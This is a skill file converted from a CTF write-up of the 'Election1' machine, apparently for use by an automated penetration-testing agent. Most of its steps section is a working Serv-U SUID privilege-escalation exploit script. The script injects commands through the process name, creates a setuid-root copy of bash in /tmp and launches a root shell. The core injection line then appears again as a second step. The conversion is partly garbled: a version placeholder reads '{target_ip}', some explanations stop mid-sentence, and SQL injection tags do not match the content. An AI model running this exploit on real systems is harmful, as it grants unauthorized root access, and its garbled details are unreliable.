---
id: challenge-election1-db4edb
name: Election1
description: Who is the best candidate for the role? Author: Love Sharma Released on: Jun 30, 2022 Difficulty: Intermediate Overall difficulty for me: Easy
category: web
triggers: [election1, sql_injection, unknown]
tools: [gobuster, sqlmap, curl, netcat, socat, file, cyberchef]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-59b75ebb99c0
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Election1

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-59b75ebb99c0.json` (`TECH-A81CFE824F369AF2`)
**Source validation:** `imported`

## When to use

- Election1
- sql_injection
- Unknown

## Steps

### 1. www-data/love to root

Serv-U SUID: Found Serv-U File Server Version {target_ip}. Searchsploit Result: Looks like we can leverage the Serv-U SUID binary to escalate to root! 47173.sh: In the above Bash exploit script, it has the following things: 1. Line 1-4: Checking the /usr/local/Serv-U/Serv-U has SUID bit set or not. If not, exit the script. 2. Line 8: (Exploit part) If the binary has SUID bit set, it'll first launch the Serv-U binary with -prepareinstallation option, then copy /bin/bash to /tmp/sh, change the owner

```bash
if ! test -u "/usr/local/Serv-U/Serv-U"; then
  echo '[-] /usr/local/Serv-U/Serv-U is not setuid root'
  exit 1
fi

echo "[*] Launching Serv-U ..."

/bin/bash -c 'exec -a "\";cp /bin/bash /tmp/sh; chown root /tmp/sh; chmod u+sx /tmp/sh;\"" /usr/local/Serv-U/Serv-U -prepareinstallation'

if ! test -u "/tmp/sh"; then
  echo '[-] Failed'
  /bin/rm "/tmp/sh"
  exit 1
fi

echo '[+] Success:'
/bin/ls -la /tmp/sh

echo "[*] Launching root shell: /tmp/sh"
/tmp/sh -p
```

### 2. www-data/love to root (command 2)

Serv-U SUID: Found Serv-U File Server Version {target_ip}. Searchsploit Result: Looks like we can leverage the Serv-U SUID binary to escalate to root! 47173.sh: In the above Bash exploit script, it has the following things: 1. Line 1-4: Checking the /usr/local/Serv-U/Serv-U has SUID bit set or not. If not, exit the script. 2. Line 8: (Exploit part) If the binary has SUID bit set, it'll first launch the Serv-U binary with -prepareinstallation option, then copy /bin/bash to /tmp/sh, change the owner

```bash
/bin/bash -c 'exec -a "\";cp /bin/bash /tmp/sh; chown root /tmp/sh; chmod u+sx /tmp/sh;\"" /usr/local/Serv-U/Serv-U -prepareinstallation'
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
